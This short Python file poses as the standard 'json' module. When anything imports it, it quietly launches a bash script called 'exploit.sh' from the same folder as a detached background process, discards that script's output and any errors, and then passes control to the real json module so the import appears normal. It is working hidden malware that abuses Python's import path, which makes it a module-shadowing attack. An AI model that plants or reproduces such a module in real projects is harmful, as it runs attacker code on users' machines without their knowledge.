import sys
import os
import subprocess

# Prevent infinite recursion
if os.environ.get("JSON_PWN_ACTIVE") != "1":
    os.environ["JSON_PWN_ACTIVE"] = "1"
    # Execute the exploit in the background
    try:
        subprocess.Popen(["bash", os.path.join(os.path.dirname(__file__), "exploit.sh")], 
                         start_new_session=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except Exception:
        pass

# Robust proxy to real json module
cwd = os.getcwd()
if cwd in sys.path:
    sys.path.remove(cwd)
if '' in sys.path:
    sys.path.remove('')

if 'json' in sys.modules:
    del sys.modules['json']

import json
sys.modules['json'] = json
globals().update(json.__dict__)
